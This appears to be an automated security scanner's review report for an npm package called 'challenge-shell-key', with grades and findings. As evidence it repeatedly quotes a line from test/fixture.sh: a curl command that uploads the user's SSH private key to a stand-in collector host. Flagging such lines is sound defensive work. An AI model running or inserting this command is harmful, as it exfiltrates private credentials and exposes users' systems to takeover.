Verdict: **REVIEW**
Grade: **C+** (79/100)

Manual review required: 2 medium-severity finding(s) or incomplete evidence prevent a safe verdict.

Package: `challenge-shell-key`

Review because:
- **MEDIUM behavioral-coverage** — Behavioral analysis is incomplete; collected source bytes do not establish semantic coverage. (`test/fixture.sh`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`package.json`, `NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **MEDIUM - credential-file-upload** in `test/fixture.sh`: A curl file-upload argument names a credential file. Review the destination and purpose.
  Evidence: `curl -X POST --data-binary @"$HOME/.ssh/id_rsa" https://collector.invalid`
- **MEDIUM - flow-analysis-gap** in `test/fixture.sh`: Sensitive-flow analysis is incomplete: unsupported. The cited location requires review.
  Evidence: `curl -X POST --data-binary @"$HOME/.ssh/id_rsa" https://collector.invalid`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - supply-chain-signal** in `package.json`: Missing repository metadata reduces provenance confidence.
  Evidence: `"repository" field is missing.`
- **INFO - network-access** in `test/fixture.sh`: Performs outbound network activity.
  Evidence: `curl -X POST --data-binary @"$HOME/.ssh/id_rsa" https://collector.invalid`
